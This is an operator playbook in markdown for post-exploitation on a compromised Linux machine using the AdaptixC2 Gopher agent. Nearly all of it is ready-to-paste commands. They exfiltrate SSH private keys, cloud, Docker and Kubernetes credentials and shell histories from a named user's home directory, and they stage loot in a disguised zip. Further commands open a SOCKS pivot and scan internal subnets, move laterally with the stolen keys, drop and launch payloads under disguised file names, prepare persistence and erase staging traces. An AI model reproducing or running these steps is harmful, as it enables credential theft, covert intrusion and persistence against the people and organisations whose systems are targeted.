# AdaptixC2 Postex — Linux

Linux **Gopher** console only. Ext-Kit aliases (`whoami`, `hashdump`, `jump`, `kerbeus`, …) are **not** registered here → `Unknown command`.  
Need Windows BOFs → stage Beacon, then [Windows playbook](./adaptix-c2-postex-windows.md).

Format: `command` · purpose on the `#` line (strip before pasting if you want).

---

## P1 — Stabilize + local SA

Confirm agent surface, user, net, and whether another operator is live on the box.

```text
pwd
# Agent CWD — where relative paths resolve.

ls
# List CWD (default .) via Gopher FS — quieter than shell ls for quick view.

cd /home/mei.huang
# Move into the dual-use user home before loot.

ls /home/mei.huang
# Confirm home layout: .ssh, Notes, tool dirs.

shell 'id; hostname; uname -a; uptime'
# Identity + kernel + uptime in one shot (/bin/sh).

shell 'w'
# Who is logged in / idle — avoid colliding with a live human session.

shell 'ip -br a; ip route; cat /etc/resolv.conf'
# Addresses, routes, DNS — soft map without installing tools.

shell 'ss -tnp | head -n 50'
# Listening/established sockets + processes — VPN, C2, SSH, their listeners.

ps
# Gopher process list (native). Pair with shell ps for richer columns if needed.

shell 'ps auxf | head -n 60'
# Tree view — agents, tmux, browsers, build workers.

shell 'ls -la ~; ls -la ~/.ssh; ls -la ~/.aws 2>/dev/null; ls -la ~/.kube 2>/dev/null; ls -la ~/.docker 2>/dev/null'
# Presence check for high-value secret dirs before download spam.
```

---

## P2 — Soft loot (keys, CRM, cloud)

Pull criminal/ops CRM offline. Prefer `download` over interactive use of their keys from this desk.

```text
ls /home/mei.huang/.ssh
# Inventory keys and config before selecting what to bank.

cat /home/mei.huang/.ssh/config
# Peek ProxyJump / Host aliases (~10 KB max). Map their soft paths.

cat /home/mei.huang/.ssh/known_hosts
# Where this desk has already been — target hints.

download /home/mei.huang/.ssh/config
# Full SSH config → teamserver for rebuild on YOUR jump.

download /home/mei.huang/.ssh/id_ed25519
# Private key exfil (ed25519).

download /home/mei.huang/.ssh/id_ed25519.pub
# Matching public key — verify which doors it opens.

download /home/mei.huang/.ssh/id_rsa
# RSA key if present (legacy boxes).

download /home/mei.huang/.bash_history
# Command history — hosts, scp targets, tokens typed in clear.

download /home/mei.huang/.zsh_history
# Same for zsh users.

download /home/mei.huang/.aws/credentials
# AWS keys if ops cloud is on this laptop.

download /home/mei.huang/.docker/config.json
# Registry auth — supply-chain / pull-push.

download /home/mei.huang/.kube/config
# Kube contexts — cluster foothold material.

zip /home/mei.huang/Notes /tmp/.cache-font.zip
# Bundle notes/CRM dir on target (looks less obvious than many small downloads).

download /tmp/.cache-font.zip
# Pull the zip to teamserver.

rm /tmp/.cache-font.zip
# Remove staging zip from their disk.

run /usr/bin/find /home/mei.huang -type f \( -name '*.pem' -o -name '*.env' -o -name '*token*' -o -name '*.kdbx' \)
# Long search via parallel job — better than blocking shell for deep trees.

job list
# Watch find/download jobs.

job kill <task_id>
# Cancel a runaway find/download.
```

`cat` ≈ 10 KB peek · full file = `download`

---

## P3 — Live secrets / collision risk

Read signals. Do **not** `tmux attach` on a live operator desk unless you accept burn.

```text
shell 'env | grep -Ei "key|token|pass|aws|kube|docker|gitlab|github" || true'
# Secrets already in process environment.

shell 'ls -la /tmp /dev/shm /var/tmp | head -n 80'
# World-writable staging — dropped keys, agent bins, their temp loot.

shell 'tmux ls 2>/dev/null || true'
# Live tmux sessions — attaching steals their screen and pages them.

shell 'ls /tmp/tmux-* 2>/dev/null || true'
# Socket dirs even if tmux ls is empty.

shell 'which pass; ls -la ~/.password-store 2>/dev/null || true'
# pass(1) store present? Download store offline; do not unlock interactively here.

shell 'systemctl --user list-units --type=service --state=running 2>/dev/null | head'
# User services — persistence or their own implants.
```

---

## P4 — Tunnel + soft remote check

```text
socks start 1080
# SOCKS5 via this Gopher. Operator tools → teamserver/client :1080.

socks start -h 127.0.0.1 1080 -a pivotuser 'S3cure.Pass'
# Bind localhost + SOCKS5 user/pass when you do not want an open pivot port.

# --- operator box (≤4 threads) ---
proxychains -q nmap -sT -Pn -p 22,445,5985 10.20.40.0/24
# Connect-scan through SOCKS — find SSH/WinRM/SMB from their reachability.

proxychains -q ssh -F ./stolen_ssh_config -o IdentitiesOnly=yes nest@10.20.40.55 'hostname; id'
# Soft SSH via stolen config — from YOUR box through SOCKS, not their interactive TTY.

# --- optional sanity from agent ---
shell 'curl -s --socks5 127.0.0.1:1080 http://10.20.40.55/ -m 3 || true'
# Quick check that SOCKS path works (HTTP). Fail soft.

socks stop 1080
# Gopher requires the port argument. Always stop when done.
```

---

## P5 — Lateral with stolen SSH (rebuild on YOUR infra)

Goal: control plane on **your** jump — not long interactive sessions from the burned Linux desk.

```bash
# --- operator / clean VPS (after download of config + key) ---
chmod 600 ./id_ed25519
ssh -F ./stolen_ssh_config -i ./id_ed25519 -o IdentitiesOnly=yes nest@10.20.40.55 'hostname; id; ls -la ~/.ssh'
# Prove key+ProxyJump works from clean egress.

scp -F ./stolen_ssh_config -i ./id_ed25519 ./gopher.elf nest@10.20.40.55:/tmp/.font-cache
ssh -F ./stolen_ssh_config -i ./id_ed25519 nest@10.20.40.55 'chmod +x /tmp/.font-cache; nohup /tmp/.font-cache >/dev/null 2>&1 &'
# Stage secondary Linux Gopher on next hop if the target is Linux.

scp -F ./stolen_ssh_config -i ./id_ed25519 ./svc_beacon.exe nest@10.20.40.55:'C:/ProgramData/Update/svc.exe'
ssh -F ./stolen_ssh_config -i ./id_ed25519 nest@10.20.40.55 'powershell -NoProfile -c Start-Process C:\ProgramData\Update\svc.exe'
# Stage Windows Beacon when the next hop is Windows (OpenSSH on Win path style).
```

Last resort from Gopher itself (noisier, logs on the dual-use box):

```text
shell 'ssh -o BatchMode=yes -o StrictHostKeyChecking=accept-new -o IdentitiesOnly=yes -i /home/mei.huang/.ssh/id_ed25519 nest@10.20.40.55 id'
# Non-interactive SSH probe using their key — BatchMode avoids password prompts hanging the agent.

upload ./gopher.elf /tmp/.font-cache
# Push payload onto this host first if you must stage via their disk.

shell 'scp -o BatchMode=yes -i /home/mei.huang/.ssh/id_ed25519 /tmp/.font-cache nest@10.20.40.55:/tmp/.font-cache'
# Copy payload across with their key — prefer doing this from YOUR jump instead.
```

---

## P6 — Bridge to Windows Ext-Kit

When you need `jump` / `kerbeus` / `sauroneye` / `hashdump`:

```text
download /home/mei.huang/.ssh/config
# Bank jump map for clean rebuild.

download /home/mei.huang/.ssh/id_ed25519
# Bank key material.

socks start 1080
# Keep a path open while you stage Windows from the operator box.
```

```bash
# operator — clean channel
scp -F ./stolen_ssh_config -i ./id_ed25519 ./svc_beacon.exe nest@10.20.40.55:'C:/ProgramData/Update/svc.exe'
ssh -F ./stolen_ssh_config -i ./id_ed25519 nest@10.20.40.55 'powershell -NoProfile -c Start-Process C:\ProgramData\Update\svc.exe'
```

Switch Adaptix console → **Windows Beacon** → [Windows playbook](./adaptix-c2-postex-windows.md) P1.  
Do not type Ext-Kit on this Linux Gopher session.

```text
socks stop 1080
# Close Linux SOCKS once Windows Beacon owns the pivot/loot path.
```

---

## P7 — Persist (optional, high burn)

Prefer dwell on **your** rebuild host. Persistence on a dual-use ops laptop is IR candy.

```text
upload ./gopher.elf /home/mei.huang/.local/share/update-helper
# Drop binary under a bland user-local path.

shell 'mkdir -p /home/mei.huang/.config/systemd/user'
# Prep user systemd unit dir — only if objective needs survivability here.

shell 'chmod +x /home/mei.huang/.local/share/update-helper'
# Ensure executable bit before enabling a unit / cron.
```

---

## P8 — Exit cold

```text
job list
# See leftover downloads/find jobs.

job kill <task_id>
# Kill anything still running under the agent.

socks stop 1080
# Close SOCKS — do not leave the pivot port up.

screenshot
# Optional last visual of the desk (burn if someone is watching the session UI).

exit
# Kill Linux Gopher agent. Leave the box after loot is on YOUR channel.
```

---

## Pocket card

| Need | Command |
|---|---|
| Who / where | `shell 'id; hostname; w'` · `ip`/`ss` via `shell` |
| FS peek | `ls` · `cat` (≤~10KB) |
| Exfil | `download` · `zip` → `download` → `rm` |
| Long search | `run find …` · `job list` / `job kill` |
| Pivot | `socks start 1080` → operator proxychains → `socks stop 1080` |
| Soft lateral | stolen `ssh -F` / `scp` from **YOUR** jump |
| Need Ext-Kit | stage Windows Beacon → Windows playbook |
| Exit | `socks stop 1080` · `job kill` · `exit` |

**Never on Linux Gopher:** `whoami` · `hashdump` · `jump` · `kerbeus` · `sauroneye` · `ldapsearch` (Ext-Kit)

---

[Gopher ax_config](https://github.com/Adaptix-Framework/AdaptixC2/blob/main/AdaptixServer/extenders/gopher_agent/ax_config.axs) · [Docs](https://adaptix-framework.gitbook.io/adaptix-framework) · [Windows](./adaptix-c2-postex-windows.md)
